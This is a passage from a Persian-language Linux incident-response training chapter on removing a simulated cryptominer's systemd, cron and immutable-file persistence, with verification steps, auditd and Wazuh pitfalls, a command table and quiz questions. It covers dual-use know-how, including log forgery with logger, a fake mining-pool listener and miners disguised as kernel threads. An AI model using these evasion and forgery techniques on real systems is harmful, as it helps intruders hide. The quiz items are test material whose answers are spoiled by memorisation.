- ‏**ssh-keygen -lf** : باید بگوید فایل کلیدی ندارد یا فقط کلیدهای شناخته‌شده را نشان دهد.

**2. ‏persistence را بردارید، به ترتیب**

```bash
# SRV-LNX01, root shell
chattr -i /etc/systemd/system/systemd-network-check.service /usr/lib/systemd/systemd-network-check /var/tmp/.font-unix/kswapd0
crontab -l | grep -v -F '/usr/lib/systemd/systemd-network-check' | crontab -
crontab -l
systemctl disable --now systemd-network-check.service
systemctl status systemd-network-check.service --no-pager | head -n 3
```

چرا این ترتیب:

- ‏**اول chattr -i** : بدون آن، `rm` حتی با root می‌گوید `Operation not permitted`.
- ‏**بعد cron** : اگر cron بماند و miner را بکشید، در 10 دقیقهٔ بعد برمی‌گردد.
- ‏**بعد disable --now** : ‏`--now` سرویس را stop هم می‌کند.
  ‏KillMode پیش‌فرض service برابر control-group است، پس systemd همهٔ processهای cgroup را می‌کشد: watchdog، miner و sleep.
  نیازی به kill جداگانه نیست.

اگر `crontab -l` بعد از این کار خالی بود، می‌گوید `no crontab for root` یا یک crontab خالی نشان می‌دهد. هر دو درست است.

**3. پاک کردن فایل‌ها**

```bash
# SRV-LNX01, root shell
ps -eo pid,args | grep -E '\[kworker/1:2\]$|systemd-network-check' | grep -v grep
rm -f /etc/systemd/system/systemd-network-check.service /usr/lib/systemd/systemd-network-check
rm -rf /var/tmp/.font-unix
systemctl daemon-reload
systemctl list-unit-files | grep -c network-check
```

خط اول نباید خروجی داشته باشد.
خط آخر باید `0` باشد.
اگر process هنوز زنده بود، PID آن را با `kill` بکشید و دوباره چک کنید.
هرگز `pkill kswapd0` نزنید. روی اسم match می‌کند و به kernel thread واقعی هم signal می‌فرستد. kernel آن را نادیده می‌گیرد، ولی این عادت روزی روی یک process واقعی گران تمام می‌شود.

**4. ریشهٔ مشکل**

```bash
# SRV-LNX01, root shell
cp -a /etc/sudoers.d/90-deploy /root/ir/srv-lnx01-20261210/
rm /etc/sudoers.d/90-deploy
visudo -c
```

- رمز deploy ضعیف بود و password authentication از هر جایی باز بود.
  رمز را عوض کنید، و برای حساب‌های سرویس `PasswordAuthentication no` بگذارید، مثلاً با یک بلوک `Match User deploy` در یک فایل داخل `/etc/ssh/sshd_config.d/` (فصل‌های hardening).
- ‏sudo بی‌رمز با ALL یعنی deploy عملاً root است. فقط دستورهایی را که deploy واقعاً لازم دارد اجازه دهید.
- ‏SSH از segment مربوط به attacker نباید به سرور برسد. این کار firewall است.

در lab، اگر برای فصل‌های بعد دوباره حساب deploy را لازم دارید، دستورهای بخش 3.1 را دوباره اجرا کنید.

**5. ‏scope**

مهاجم رمز deploy را دارد.
اگر همین رمز یا همین حساب روی سرورهای دیگر هست، آن‌ها هم در خطرند.

```text
# Wazuh dashboard, Threat Hunting, last 7 days
data.srcip:"10.10.99.5" or (rule.id:(5715 or 40112 or 100220) and data.dstuser:"deploy")
```

و fingerprint کلید root را روی همهٔ سرورها جست‌وجو کنید.

**تصمیم واقعی در محیط client** : مهاجم root داشت.
بعد از root، «پاک کردن» یعنی اعتماد به اینکه همه چیز را پیدا کرده‌اید.
توصیهٔ استاندارد rebuild سرور از image سالم و برگرداندن داده‌ها است.
اگر client پاک کردن را انتخاب کرد، این تصمیم و ریسکش را در گزارش بنویسید.
در lab، پاک کردن را برای یادگیری انجام می‌دهیم.

### 4.5 Verification

```bash
# SRV-LNX01, root shell
bash BASE-02-proc-triage.sh
bash BASE-02-hunt-persistence.sh --days 2 | grep -E '^\[HIGH\]'
ss -tnp | grep -F ':3333'
ls -la /var/tmp/.font-unix /dev/shm/kswapd0 2>&1
uptime
```

انتظار:

- ‏**proc-triage** : هیچ خطی زیر header نباشد، و در Top 5 هیچ process با CPU بالا نباشد.
- ‏**hunt** : هیچ خط HIGH نباشد.
- ‏**ss** : خروجی خالی.
- ‏**ls** : هر دو `No such file or directory`.
- ‏**uptime** : ‏load average 1 دقیقه‌ای زیر 0.2 برود. عدد 15 دقیقه‌ای کندتر پایین می‌آید.

بعد دو تست زمانی:

- ‏**تست cron** : ‏15 دقیقه صبر کنید (بیشتر از فاصلهٔ 10 دقیقه‌ای cron) و دوباره proc-triage بزنید. نباید چیزی برگردد.
- ‏**تست reboot** : فقط در lab، سرور را reboot کنید و همان دستورها را دوباره بزنید. در محیط client، reboot را با صاحب سرور هماهنگ کنید.

آخر سر خود اسکریپت شبیه‌سازی:

```bash
# SRV-LNX01, root shell
bash BASE-02-simulate-miner.sh --status
```

```text
== files
ls: cannot access '/var/tmp/.font-unix': No such file or directory
ls: cannot access '/usr/lib/systemd/systemd-network-check': No such file or directory
ls: cannot access '/etc/systemd/system/systemd-network-check.service': No such file or directory
== attributes
lsattr: No such file or directory while trying to stat /var/tmp/.font-unix/kswapd0
lsattr: No such file or directory while trying to stat /usr/lib/systemd/systemd-network-check
lsattr: No such file or directory while trying to stat /etc/systemd/system/systemd-network-check.service
== processes
== root crontab
(no entry)
== root authorized_keys entries from the simulation
0
== unit
Failed to get unit file state for systemd-network-check.service: No such file or directory
inactive
```

در Wazuh، در 30 دقیقهٔ بعد از پاک‌سازی نباید alert جدیدی از 100230 تا 100234 بیاید.
اگر چیزی جا مانده بود، `--cleanup` همهٔ آثار شبیه‌سازی را برمی‌دارد، یا snapshot را برگردانید.
‏ruleهای MikroTik را هم بعد از تمرین پاک کنید:

```text
# MikroTik router, terminal
/ip firewall filter remove [find where comment~"IR-20261210"]
```

## 5. اشتباه‌های رایج و نکته‌های میدانی

- ‏**دنبال auth.log روی هر Linuxی** : روی RHEL و خانواده‌اش اسم فایل `/var/log/secure` است.
  روی Debian 12 به بعد rsyslog به‌طور پیش‌فرض نصب نیست و اصلاً auth.log وجود ندارد.
  منبع مطمئن روی همه journal است.
- ‏**journal غیر دائمی روی RHEL** : با `Storage=auto` و بدون پوشهٔ `/var/log/journal`، journal در RAM است و با reboot پاک می‌شود.
  اول investigation با `journalctl --list-boots` ببینید چند boot در دسترس است.
- ‏**ساعت بدون سال و timezone** : فرمت پیش‌فرض journalctl و syslog کلاسیک سال و timezone ندارد.
  در گزارش از `-o short-iso` یا `--utc` استفاده کنید.
- ‏**اعتماد به متن لاگ** : هر کاربر محلی می‌تواند با `logger -p auth.info -t sshd` یک خط جعلی در auth.log بنویسد.
  برای خط مهم، فیلدهای `_COMM`، `_EXE` و `_TRANSPORT` را در journal با `-o verbose` ببینید.
- ‏**ruleهای auditd با auditctl** : ruleی که با `auditctl` اضافه می‌کنید با restart از بین می‌رود.
  ‏ruleهای دائمی در `/etc/audit/rules.d/` و با `augenrules --load`.
- ‏**`-e 2` در lab** : بعد از آن تغییر ruleها فقط با reboot ممکن است.
  در production خوب است، در lab آزاردهنده. برای همین در فایل این فصل comment شده.
- ‏**ترتیب ruleهای auditd** : برای syscall ruleها اولین match برنده است و key همان rule ثبت می‌شود.
  ‏watch روی یک ابزار (مثل chattr) باید قبل از rule کلی execve بیاید.
- ‏**watch روی پوشه‌ای که parent ندارد** : ‏auditctl خطا می‌دهد و بدون `-c` بقیهٔ فایل load نمی‌شود.
  بعد از هر load، `auditctl -l | wc -l` را با تعداد ruleهای فایل مقایسه کنید.
- ‏**comm کوتاه‌شده** : comm حداکثر 15 کاراکتر است.
  ‏`systemd-network-check` در ps، auditd و Wazuh به شکل `systemd-network` دیده می‌شود.
  روی comm کامل rule ننویسید. از exe استفاده کنید.
- ‏**%CPU در ps** : ستون %CPU در ps میانگین کل عمر process است، نه مصرف لحظه‌ای.
  ‏process که یک ساعت بیکار بوده و الان 100% می‌سوزاند، در ps عدد کمی نشان می‌دهد. برای لحظه از top استفاده کنید.
- ‏**`last` خالی** : ‏sessionهای SSH بدون pty (‏`ssh host 'command'`، اسکریپت‌ها، ابزارهای brute force) در wtmp نیستند.
  ‏`last` خالی یعنی «login تعاملی نبوده»، نه «login نبوده».
- ‏**مسیر crontab کاربر** : Debian و Ubuntu در `/var/spool/cron/crontabs/USER` و RHEL در `/var/spool/cron/USER`.
  لاگ cron در RHEL در `/var/log/cron` است.
- ‏**فقط `systemctl list-unit-files`** : unitهای transient و unitهایی که generatorها می‌سازند در `/run/systemd/` هستند.
  ‏`systemd-delta` و `systemctl list-units --all` را هم ببینید.
- ‏**user unitها و linger** : unit در `~/.config/systemd/user/` برای کاربری که linger دارد بدون login هم اجرا می‌شود.
  ‏`ls /var/lib/systemd/linger/` فهرست کاربرهای linger را می‌دهد.
- ‏**اسم service مربوط به SSH** : در Debian و Ubuntu `ssh` و در RHEL `sshd`.
  از Ubuntu 22.10 به بعد ssh به‌طور پیش‌فرض با `ssh.socket` فعال می‌شود. بعد از عوض کردن Port یا ListenAddress، `systemctl daemon-reload` و `systemctl restart ssh.socket` لازم است.
- ‏**sshd_config** : برای بیشتر گزینه‌ها اولین مقدار برنده است و `Include` مربوط به `sshd_config.d` در بالای فایل است.
  یک `PermitRootLogin no` در انتهای فایل اثری ندارد اگر یک فایل در `sshd_config.d` قبلاً yes گفته باشد.
  همیشه با `sshd -T` تنظیم مؤثر را بخوانید.
- ‏**`passwd -l` برای بستن حساب** : login با کلید SSH را نمی‌بندد.
  ‏`usermod --expiredate 1` لازم است.
- ‏**`pkill` با اسم** : اسم process قابل جعل است و ممکن است به kernel thread یا process سالم بخورد.
  با PID کار کنید.
- ‏**Wazuh و journald** : از Wazuh 4.9 به بعد agent روی Linux با systemd به‌طور پیش‌فرض journald را می‌خواند و auth.log و syslog را نمی‌خواند.
  اگر auth.log را دستی اضافه کنید، هر خط دو بار alert می‌شود.
- ‏**audit.log در Wazuh** : به‌طور پیش‌فرض جمع نمی‌شود. باید localfile با `log_format` برابر audit اضافه کنید.
- ‏**dpkg -S و usr-merge** : در Ubuntu 24.04 `/bin` به `/usr/bin` لینک است.
  ‏`dpkg -S /usr/bin/bash` ممکن است چیزی پیدا نکند چون package فایل را با مسیر `/bin/bash` ثبت کرده، یا برعکس.
  هر دو مسیر را امتحان کنید. اسکریپت hunt این کار را می‌کند.
- ‏**restart مربوط به auditd روی RHEL** : unit آن `RefuseManualStop=yes` دارد و `systemctl restart auditd` خطا می‌دهد.
  از `service auditd restart` استفاده کنید.
  ‏unit مربوط به Ubuntu 24.04 این تنظیم را ندارد.
- ‏**sudo-rs در Ubuntu 26.04** : ‏Ubuntu 26.04 به‌طور پیش‌فرض sudo-rs دارد.
  فرمت لاگ آن را تست نکرده‌ام. قبل از اعتماد به ruleهای 5400 و 100225 روی 26.04، یک sudo آزمایشی بزنید و alert را ببینید.
- ‏**sshd-session در OpenSSH 9.8 به بعد** : بخشی از لاگ‌ها با اسم برنامهٔ `sshd-session` می‌آیند.
  ‏decoder مربوط به Wazuh 4.14.11 با پیشوند sshd match می‌کند و مشکلی ندارد، ولی query یا ruleی که `program_name` را دقیقاً برابر sshd می‌خواهد آن‌ها را از دست می‌دهد.
- ‏**binary پاک‌شده بعد از update** : بعد از update یک package، processهای قدیمی همان سرویس هم `(deleted)` در exe نشان می‌دهند.
  این benign است. با `dpkg.log` یا `dnf history` و مسیر package تطبیق دهید.

## 6. نکته‌های senior در برابر junior

### 6.1 «auditd روشن است، پس chattr را می‌بینیم»

- ‏**موقعیت** : یک rule کلی execve با key مربوط به exec دارید و یک watch جدا با `-p x` روی `/usr/bin/chattr` با key مخصوص خودش.
  یک alert روی key مربوط به chattr نوشته‌اید.
- ‏**junior** : هر دو rule را load می‌کند، `auditctl -l` هر دو را نشان می‌دهد و فرض می‌کند alert کار می‌کند.
- ‏**senior** : یک بار `chattr +i` روی یک فایل تست می‌زند و key را در ausearch نگاه می‌کند.
  می‌بیند event با key مربوط به exec ثبت شده، نه key مربوط به chattr.
  برای syscall ruleها اولین rule که match کند برنده است، و watch با `-p x` هم در عمل یک syscall rule روی exec است.
  ‏senior watch ابزارها را بالای rule کلی می‌گذارد و دوباره تست می‌کند.
  این را در lab این فصل دقیقاً همین‌طور دیدم.
- ‏**درس** : rule load شده با rule کارکرده فرق دارد. هر rule یک تست مثبت می‌خواهد.

### 6.2 فیلتر auid برای کم کردن نویز

- ‏**موقعیت** : حجم audit زیاد است و کسی پیشنهاد می‌دهد به rule مربوط به execve شرط `-F auid>=1000 -F auid!=unset` اضافه شود، همان‌طور که در خیلی از نمونه‌configها هست.
- ‏**junior** : موافقت می‌کند. نویز سرویس‌ها و cron حذف می‌شود و فقط کارهای کاربرها می‌ماند.
- ‏**senior** : می‌پرسد miner چطور اجرا می‌شود.
  در سناریوی این فصل، miner را systemd اجرا کرد و auid آن unset بود.
  با آن فیلتر، اجرای miner از /dev/shm اصلاً ثبت نمی‌شد و rule 100204 هیچ‌وقت alert نمی‌داد.
  ‏senior نویز را با exclude کردن مسیرهای مشخص و شناخته‌شده کم می‌کند، نه با حذف کل processهای سیستمی، و rule جدا برای اجرا از مسیرهای writable را بدون فیلتر auid نگه می‌دارد.
- ‏**درس** : persistence یعنی اجرا بدون login. فیلتری که processهای بدون login را حذف کند، persistence را کور می‌کند.

### 6.3 ‏kill کردن miner

- ‏**موقعیت** : ‏process با CPU 100% پیدا شده و client می‌خواهد سرور سریع درست شود.
- ‏**junior** : ‏`kill -9` می‌زند. CPU پایین می‌آید و ticket را می‌بندد.
  یک دقیقه بعد watchdog miner را برمی‌گرداند، یا 10 دقیقه بعد cron.
  حالا exe پاک‌شده دیگر از /proc قابل برگرداندن نیست و اتصال به pool هم دیده نمی‌شود.
- ‏**senior** : اول از /proc و فایل‌ها evidence جمع می‌کند.
  بعد از cgroup به unit می‌رسد، همهٔ persistence را پیدا می‌کند و به ترتیب برمی‌دارد: chattr، cron، unit.
  ‏process را با stop کردن unit می‌کشد، چون systemd کل cgroup را می‌کشد.
- ‏**درس** : ‏kill کردن علامت را درمان می‌کند و evidence را از بین می‌برد. اول بفهمید چه چیزی آن را برمی‌گرداند.

### 6.4 ‏auth.log می‌گوید root از بیرون login کرد

- ‏**موقعیت** : یک hunt در auth.log خطی پیدا می‌کند: `sshd[4445]: Accepted password for root from 203.0.113.50`.
  ‏PermitRootLogin روی سرور `without-password` است.
- ‏**junior** : حادثهٔ بحرانی اعلام می‌کند و سرور را از شبکه جدا می‌کند.
- ‏**senior** : قبل از escalate، همان لحظه را در journal با `-o verbose` نگاه می‌کند.
  ‏`_COMM` برابر logger است، نه sshd، و `_TRANSPORT` برابر syslog است. در auditd هم هیچ USER_LOGIN برای آن زمان نیست.
  ‏PID 4445 هم هیچ‌وقت یک process مربوط به sshd نبوده.
  نتیجه: یک کاربر محلی خط جعلی نوشته. این هم یک یافته است، ولی یافتهٔ دیگری: چه کسی و چرا.
- ‏**درس** : متن syslog ادعاست. فیلدهای trusted در journal و auditd شاهدند.

### 6.5 ‏«last چیزی نشان نمی‌دهد»

- ‏**موقعیت** : ‏client می‌پرسد آیا کسی شب گذشته با حساب deploy وارد شده.
- ‏**junior** : ‏`last deploy` می‌زند، چیزی نمی‌بیند و می‌گوید نه.
- ‏**senior** : می‌داند wtmp فقط sessionهایی را دارد که pty گرفته‌اند.
  ‏Accepted در auth.log یا journal، «New session» در logind و USER_LOGIN در auditd را چک می‌کند و دو login پیدا می‌کند.
- ‏**درس** : یک منبع منفی فقط چیزی را رد می‌کند که آن منبع ثبت می‌کند.

### 6.6 ‏pgrep kswapd0

- ‏**موقعیت** : ‏threat intel می‌گوید miner با اسم kswapd0 پنهان می‌شود.
  یک analyst روی 50 سرور `pgrep -l kswapd0` اجرا می‌کند.
- ‏**junior** : روی همهٔ 50 سرور نتیجه می‌گیرد و وحشت می‌کند، یا برعکس، چون روی سرور آلوده هم فقط یک خط آمده، فکر می‌کند همان kernel thread است.
- ‏**senior** : می‌داند kswapd0 یک kernel thread واقعی روی هر Linux است.
  به‌جای اسم، ویژگی‌هایی را می‌شمارد که مهاجم نمی‌تواند جعل کند: PPID برابر 2، نبودن exe، VSZ صفر، flag مربوط به PF_KTHREAD در stat.
  مثلاً: هر process که comm آن شبیه kernel thread است ولی `/proc/PID/exe` دارد.
- ‏**درس** : روی ویژگی‌هایی که kernel تعیین می‌کند hunt کنید، نه روی اسمی که مهاجم انتخاب می‌کند.

### 6.7 ‏brute force و login موفق شش دقیقه بعد

- ‏**موقعیت** : ‏Wazuh rule 40112 دارد: login موفق از IPی که قبلاً alert مربوط به authentication failure داشته.
- ‏**junior** : فرض می‌کند هر «brute force و بعد موفقیت» را می‌گیرد.
- ‏**senior** : ‏rule را در `0280-attack_rules.xml` می‌خواند و `timeframe="240"` را می‌بیند.
  در سناریوی این فصل، login مهاجم شش دقیقه بعد بود و 40112 فقط login خود hydra را گرفت.
  اگر ابزار مهاجم فقط رمز را پیدا کند و login تست نکند، 40112 هیچ‌وقت alert نمی‌دهد.
  ‏senior یک rule با پنجرهٔ طولانی‌تر اضافه می‌کند (100220، یک ساعت) و هزینه‌اش را می‌پذیرد: state بیشتر روی manager و کمی false positive برای adminی که رمزش را چند بار اشتباه زده.
- ‏**درس** : هر correlation یک پنجرهٔ زمانی دارد و مهاجم صبور بیرون آن پنجره کار می‌کند.

### 6.8 ‏PermitRootLogin no، ولی root login کرد

- ‏**موقعیت** : در hardening review، خط آخر `/etc/ssh/sshd_config` می‌گوید `PasswordAuthentication no`.
  ولی brute force موفق با رمز در لاگ‌ها هست.
- ‏**junior** : فکر می‌کند sshd restart نشده و restart می‌کند. مشکل می‌ماند.
- ‏**senior** : ‏`sshd -T | grep -i passwordauthentication` می‌زند و `yes` می‌بیند.
  بعد `grep -rn PasswordAuthentication /etc/ssh/sshd_config.d/` و یک فایل پیدا می‌کند که مقدار yes دارد.
  چون `Include` بالای فایل اصلی است و اولین مقدار برنده است، خط آخر فایل اصلی بی‌اثر است.
  در بعضی imageهای cloud، cloud-init چنین فایلی را در `sshd_config.d` می‌سازد. این را در lab خودم ندیدم و از گزارش‌های رایج می‌دانم.
- ‏**درس** : فایل config نیت است. `sshd -T` واقعیت است.

## 7. خلاصهٔ دستورها و queryها

| دستور یا query | ابزار | کاربرد | مثال آماده |
|---|---|---|---|
| journalctl -u | ‏bash روی SRV-LNX01 | لاگ یک unit در بازهٔ زمانی | `journalctl -u ssh --since "2026-12-10 03:00" --until "2026-12-10 03:30" -o short-iso --no-pager` |
| journalctl -o verbose | ‏bash روی SRV-LNX01 | فیلدهای trusted یک خط | `journalctl -u ssh --since "2026-12-10 03:18:40" --until "2026-12-10 03:18:41" -o verbose --no-pager` |
| journalctl -t | ‏bash روی SRV-LNX01 | لاگ با SYSLOG_IDENTIFIER | `journalctl -t CRON --since today --no-pager` |
| journalctl --list-boots | ‏bash روی SRV-LNX01 | چند boot در journal هست | `journalctl --list-boots --no-pager` |
| logger | ‏bash روی SRV-LNX01 | تست جعل لاگ (فقط lab) | `logger -p auth.info -t sshd --id=4445 "BASE02 forgery test"` |
| auditctl -s | ‏bash روی SRV-LNX01 | وضعیت auditd و lost | `auditctl -s` |
| auditctl -l | ‏bash روی SRV-LNX01 | ‏ruleهای load شده | `auditctl -l \| grep -c base02` |
| augenrules | ‏bash روی SRV-LNX01 | بارگذاری دائمی ruleها | ‏`augenrules --check` و `augenrules --load` |
| ausearch -k | ‏bash روی SRV-LNX01 | ‏eventهای یک key | `ausearch -k base02_persist -ts today -i` |
| ausearch --session | ‏bash روی SRV-LNX01 | همهٔ کارهای یک login | `ausearch --session 14 --format text` |
| ausearch -ul | ‏bash روی SRV-LNX01 | ‏eventهای یک auid | `ausearch -ul 1001 -k base02_exec -i` |
| ausearch -x | ‏bash روی SRV-LNX01 | اجرای یک فایل | `ausearch -k base02_exec -x /dev/shm/kswapd0 -i` |
| ausearch -f | ‏bash روی SRV-LNX01 | ‏eventهای یک مسیر | `ausearch -f /etc/systemd/system/systemd-network-check.service -i` |
| top | ‏bash روی SRV-LNX01 | ‏CPU لحظه‌ای | `top -b -n 1 -o %CPU \| head -n 15` |
| ps | ‏bash روی SRV-LNX01 | ‏comm، args، PPID و زمان | `ps -eo pid,ppid,user,pcpu,etime,stat,comm,args --sort=-pcpu \| head` |
| readlink /proc/PID/exe | ‏bash روی SRV-LNX01 | مسیر واقعی فایل اجرایی | `ls -l /proc/4235/exe` |
| /proc/PID/cmdline | ‏bash روی SRV-LNX01 | ‏argv کامل | `tr '\0' ' ' < /proc/4235/cmdline; echo` |
| /proc/PID/cgroup | ‏bash روی SRV-LNX01 | ‏unit یا session صاحب process | `cat /proc/4235/cgroup` |
| /proc/PID/environ | ‏bash روی SRV-LNX01 | ‏environment اولیه (حساس) | `tr '\0' '\n' < /proc/4235/environ` |
| sha256sum /proc/PID/exe | ‏bash روی SRV-LNX01 | ‏hash فایل پاک‌شده | `sha256sum /proc/4235/exe` |
| cp /proc/PID/exe | ‏bash روی SRV-LNX01 | برگرداندن فایل پاک‌شده | `cp /proc/4235/exe /root/ir/srv-lnx01-20261210/pid4235.exe.bin` |
| ss -tnp | ‏bash روی SRV-LNX01 | اتصال‌های یک process | `ss -tnp \| grep -F 'pid=4235,'` |
| systemctl status | ‏bash روی SRV-LNX01 | ‏unit، cgroup و CPU | `systemctl status systemd-network-check.service --no-pager` |
| systemctl cat | ‏bash روی SRV-LNX01 | متن unit و drop-inها | `systemctl cat systemd-network-check.service` |
| systemctl list-unit-files | ‏bash روی SRV-LNX01 | ‏unitهای enabled | `systemctl list-unit-files --state=enabled --no-pager` |
| systemctl list-timers | ‏bash روی SRV-LNX01 | ‏timerها | `systemctl list-timers --all --no-pager` |
| systemd-delta | ‏bash روی SRV-LNX01 | ‏override و unitهای جایگزین | `systemd-delta --no-pager` |
| crontab -l -u | ‏bash روی SRV-LNX01 | ‏crontab یک کاربر | `crontab -l -u deploy` |
| ls cron spool | ‏bash روی SRV-LNX01 | همهٔ crontabهای کاربرها | ‏`ls -la /var/spool/cron/crontabs/` (RHEL: `/var/spool/cron/`) |
| atq | ‏bash روی SRV-LNX01 | ‏jobهای at | `atq` |
| sshd -T | ‏bash روی SRV-LNX01 | تنظیم مؤثر sshd | `sshd -T \| grep -Ei 'permitrootlogin\|passwordauthentication\|authorizedkeysfile'` |
| ssh-keygen -lf | ‏bash روی SRV-LNX01 | ‏fingerprint کلیدها | `ssh-keygen -lf /root/.ssh/authorized_keys` |
| last / lastb | ‏bash روی SRV-LNX01 | ‏loginهای pty و ناموفق | ‏`last -n 20` و `lastb -n 20` |
| lsattr | ‏bash روی SRV-LNX01 | ‏flag مربوط به immutable | `lsattr /usr/lib/systemd/systemd-network-check` |
| chattr -i | ‏bash روی SRV-LNX01 | برداشتن immutable | `chattr -i /usr/lib/systemd/systemd-network-check` |
| dpkg -S / rpm -qf | ‏bash روی SRV-LNX01 | ‏package صاحب فایل | ‏`dpkg -S /usr/lib/systemd/systemd-network-check` (RHEL: `rpm -qf`) |
| dpkg --verify / rpm -Va | ‏bash روی SRV-LNX01 | فایل‌های تغییرکردهٔ package | ‏`dpkg --verify` (RHEL: `rpm -Va`) |
| usermod --expiredate | ‏bash روی SRV-LNX01 | بستن کامل حساب | `usermod --expiredate 1 deploy` |
| loginctl terminate-user | ‏bash روی SRV-LNX01 | بستن sessionهای زنده | `loginctl terminate-user deploy` |
| BASE-02-proc-triage.sh | ‏bash روی SRV-LNX01 | ‏scan و جمع‌آوری process | `bash BASE-02-proc-triage.sh -p 4235 --collect /root/ir/srv-lnx01-20261210` |
| BASE-02-hunt-persistence.sh | ‏bash روی SRV-LNX01 | ‏hunt مربوط به persistence | `bash BASE-02-hunt-persistence.sh --days 2 \| grep '^\[HIGH\]'` |
| wazuh-logtest | ‏Wazuh manager 10.10.10.50 | تست decoder و rule | `/var/ossec/bin/wazuh-logtest` |
| DQL | ‏Wazuh dashboard | ‏alertهای SSH روی SRV-LNX01 | `agent.name:"srv-lnx01" and rule.id:(5712 or 5763 or 40112 or 100220)` |
| DQL | ‏Wazuh dashboard | ‏alertهای این فصل | `agent.name:"srv-lnx01" and rule.groups:"base02"` |
| ncat | ‏attacker 10.10.99.5 | ‏pool جعلی برای lab | `ncat -lkv 3333 \| tee ~/pool-capture.txt` |

## 8. سؤال‌های آزمون

اول همه را حل کنید.
کلید جواب در انتهای فصل است.

**سؤال 1 (چندگزینه‌ای، آسان)** : روی RHEL 9 با تنظیمات پیش‌فرض، لاگ احراز هویت SSH در کدام فایل است؟
الف) `/var/log/auth.log`
ب) `/var/log/secure`
ج) `/var/log/messages`
د) `/var/log/sshd.log`

**سؤال 2 (چندگزینه‌ای، آسان)** : کدام مسیر در /proc فایل اجرایی واقعی یک process را نشان می‌دهد، حتی اگر مهاجم argv[0] را عوض کرده باشد؟
الف) `/proc/PID/comm`
ب) `/proc/PID/cmdline`
ج) `/proc/PID/exe`
د) `/proc/PID/status` خط Name

**سؤال 3 (جواب کوتاه)** : ‏auid در auditd چیست و چرا بعد از `sudo -i` عوض نمی‌شود؟

**سؤال 4 (جواب کوتاه)** : روی RHEL، `systemctl restart auditd` خطا می‌دهد.
چرا؟ دستور درست چیست؟

**سؤال 5 (خواندن log)** : این خروجی `ps` روی SRV-LNX01 است.
کدام خط مشکوک است و چرا؟ دست‌کم سه دلیل بیاورید.

```text
  PID  PPID USER       VSZ   RSS STAT COMMAND         COMMAND
   34     2 root         0     0 I    kworker/0:2-eve [kworker/0:2-events]
 5120     1 www-data  4480  3384 R    kworker/u4:1    [kworker/u4:1]
```

**سؤال 6 (جواب کوتاه)** : روی یک سرور RHEL 9، `journalctl --list-boots` فقط یک boot نشان می‌دهد.
چرا؟ با چه دستورهایی journal را دائمی می‌کنید؟

**سؤال 7 (نوشتن rule)** : یک rule دائمی auditd بنویسید که هر نوشتن یا تغییر attribute روی `/etc/ld.so.preload` را با key برابر `preload_watch` ثبت کند.
در کدام فایل می‌گذارید و چطور load می‌کنید؟

**سؤال 8 (نوشتن rule)** : یک rule برای ثبت همهٔ اجراها (execve و execveat) روی سیستم 64 بیتی بنویسید، شامل برنامه‌های 32 بیتی.

**سؤال 9 (خواندن log)** : این خطوط از auth.log هستند.
چه اتفاقی افتاد؟ Wazuh روی خط آخر کدام rule را می‌زند؟

```text
2026-12-10T03:12:28.110043+00:00 srv-lnx01 sshd[4117]: Failed password for deploy from 10.10.99.5 port 52682 ssh2
2026-12-10T03:12:29.884512+00:00 srv-lnx01 sshd[4119]: Failed password for deploy from 10.10.99.5 port 52686 ssh2
2026-12-10T03:12:31.522806+00:00 srv-lnx01 sshd[4120]: Accepted password for deploy from 10.10.99.5 port 52688 ssh2
2026-12-10T03:12:31.531297+00:00 srv-lnx01 sshd[4120]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(uid=0)
2026-12-10T03:12:31.560882+00:00 srv-lnx01 sshd[4120]: pam_unix(sshd:session): session closed for user deploy
```

**سؤال 10 (نوشتن query)** : با یک pipeline روی SRV-LNX01، تعداد `Failed password` را برای هر IP مبدأ از journal مربوط به ssh در 24 ساعت گذشته بشمارید و مرتب کنید.

**سؤال 11 (چندگزینه‌ای)** : روی Ubuntu 24.04، crontab کاربر deploy کجا ذخیره می‌شود؟
الف) `/etc/cron.d/deploy`
ب) `/var/spool/cron/deploy`
ج) `/var/spool/cron/crontabs/deploy`
د) `/home/deploy/.crontab`

**سؤال 12 (جواب کوتاه)** : سه راه برای اجرای کد هنگام boot با systemd بگویید که در `systemctl list-unit-files` به شکل یک فایل unit در `/etc/systemd/system` دیده نمی‌شوند یا راحت از چشم می‌افتند.

**سؤال 13 (خواندن log)** : این event را توضیح دهید.
چه کسی، چه کاری، با چه دسترسی و از چه نوع sessionی کرد؟

```text
type=SYSCALL msg=audit(12/10/26 03:18:43.701:48271) : arch=x86_64 syscall=rename success=yes exit=0 a0=0x556b66b4c1c0 a1=0x7ffd3c1e2b10 a2=0x0 a3=0xffffffff items=4 ppid=4203 pid=4241 auid=deploy uid=root gid=root euid=root suid=root fsuid=root egid=crontab sgid=crontab fsgid=crontab tty=(none) ses=14 comm=crontab exe=/usr/bin/crontab key=base02_cron
```

**سؤال 14 (نوشتن rule)** : یک rule برای Wazuh بنویسید که وقتی root با کلید SSH (publickey) login می‌کند، alert با level 10 بدهد.
‏rule پایه 5715 است و ID را در بازهٔ 100200 تا 100249 انتخاب کنید (ID آزاد: 100223).

**سؤال 15 (مصاحبه‌ای، از نکته‌های senior)** : در فایل ruleهای auditd شما یک rule کلی execve هست و بعد از آن `-w /usr/bin/chattr -p x -k chattr_use`.
‏alert شما روی key برابر chattr_use هیچ‌وقت نیامده، با اینکه مهاجم chattr زده.
چرا؟ چطور درستش می‌کنید و چطور ثابت می‌کنید درست شده؟

**سؤال 16 (مصاحبه‌ای، از نکته‌های senior)** : همکاری برای کم کردن حجم audit پیشنهاد می‌دهد `-F auid>=1000 -F auid!=unset` به rule مربوط به execve اضافه شود.
موافقید؟ با مثال از سناریوی این فصل توضیح دهید.

**سؤال 17 (مصاحبه‌ای، از نکته‌های senior)** : ‏rule 40112 در Wazuh در سناریوی این فصل فقط یکی از دو login موفق مهاجم را گرفت.
کدام را و چرا؟ چه پیشنهادی دارید و هزینه‌اش چیست؟

**سؤال 18 (جواب کوتاه)** : ‏`last deploy` چیزی نشان نمی‌دهد ولی auth.log دو Accepted برای deploy دارد.
توضیح دهید.

**سؤال 19 (سناریو)** : ساعت 02:00 UTC روی یک سرور RHEL 9، `dnf update` نسخهٔ openssh-server را به‌روز کرد.
ساعت 02:05، Wazuh alert مربوط به 100231 (DELETED_EXE) را برای `/usr/sbin/sshd (deleted)` با PID 812 و PPID 1 داد.
‏true positive است یا نه؟ چه چیزهایی را و به چه ترتیبی چک می‌کنید؟ چه اقدامی پیشنهاد می‌دهید؟

**سؤال 20 (سناریو)** : ساعت 02:14 UTC، rule 100240 (FIM) روی SRV-LNX01 می‌گوید `/home/deploy/.ssh/authorized_keys` تغییر کرده و یک کلید جدید با comment برابر `deploy@build01` اضافه شده.
